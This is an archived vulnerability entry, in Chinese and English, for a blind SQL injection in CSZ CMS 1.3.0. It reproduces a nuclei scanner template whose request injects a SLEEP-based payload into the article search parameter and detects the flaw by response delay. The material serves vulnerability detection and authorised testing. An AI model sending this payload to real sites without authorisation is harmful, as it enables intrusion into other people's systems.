---
title: 'csz-cms-sqli: CSZ CMS 1.3.0 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: CSZ CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/csz-cms-sqli.yaml
biupoc_url: https://poc.biu.life/ti/oLMRtbs1T3mBK6jfjkpPivxrkcwYrmeIug0vbueQz3bBTn2GVwamSEMwTmd-7FsEm6XSUKyFa2TAAl8pN6Ga-U2WNA
references:
- https://www.exploit-db.com/exploits/50899
- https://www.vulncheck.com/advisories/cszcms-authenticated-sql-injection-via-members-view-endpoint
- https://github.com/advisories/GHSA-hgp5-7jww-4753
- https://github.com/advisories/GHSA-36w4-rv46-8pj5
- https://nvd.nist.gov/vuln/detail/CVE-2024-58307
- https://vuldb.com/vuln/325675
- https://github.com/Huu1j/CSZ_CMS-exploit/blob/main/csz-cms-vulnerability-analysis.md
- https://www.exploit-db.com/exploits/51916
- https://s4e.io/tools/csz-cms-sql-injection-scanner
- https://nvd.nist.gov/vuln/detail/CVE-2025-63608
---

# csz-cms-sqli: CSZ CMS 1.3.0 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oLMRtbs1T3mBK6jfjkpPivxrkcwYrmeIug0vbueQz3bBTn2GVwamSEMwTmd-7FsEm6XSUKyFa2TAAl8pN6Ga-U2WNA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CSZ CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CSZ CMS version 1.3.0 suffers from multiple remote blind SQL injection vulnerabilities.

## PoC

```yaml
id: csz-cms-sqli

info:
  name: CSZ CMS 1.3.0 - SQL Injection
  author: r3Y3r53
  severity: high
  description: |
    CSZ CMS version 1.3.0 suffers from multiple remote blind SQL injection vulnerabilities.
  reference:
    - https://packetstormsecurity.com/files/167028/CSZ-CMS-1.3.0-SQL-Injection.html
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
  tags: time-based-sqli,packetstorm,sqli,csz,cms,vuln

http:
  - raw:
      - |
        @timeout: 20s
        GET /csz-cms/plugin/article/search?p=3D1%27%22)%20AND%20(SELECT%203910%20FROM%20(SELECT(SLEEP(6)))qIap)--%20ogLS HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'duration>=6'
          - 'status_code == 200'
          - 'contains(body, "CSZ CMS")'
        condition: and
# digest: 4a0a0047304502205410c227c2bb584885e2e3fe60440eb6e4f1aead0c2510ed5fcccbbe6f0546d9022100f48e735aef531ae873008e871fa0abadda18a6f076743df19adfc21e68ca0a3c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_csz-cms-sqli-csz-cms-1-3-0-sql-injection.yaml`](../../pocs/2025/2025_csz-cms-sqli-csz-cms-1-3-0-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/csz-cms-sqli.yaml
- https://www.exploit-db.com/exploits/50899
- https://www.vulncheck.com/advisories/cszcms-authenticated-sql-injection-via-members-view-endpoint
- https://github.com/advisories/GHSA-hgp5-7jww-4753
- https://github.com/advisories/GHSA-36w4-rv46-8pj5
- https://nvd.nist.gov/vuln/detail/CVE-2024-58307
- https://vuldb.com/vuln/325675
- https://github.com/Huu1j/CSZ_CMS-exploit/blob/main/csz-cms-vulnerability-analysis.md
- https://www.exploit-db.com/exploits/51916
- https://s4e.io/tools/csz-cms-sql-injection-scanner
- https://nvd.nist.gov/vuln/detail/CVE-2025-63608
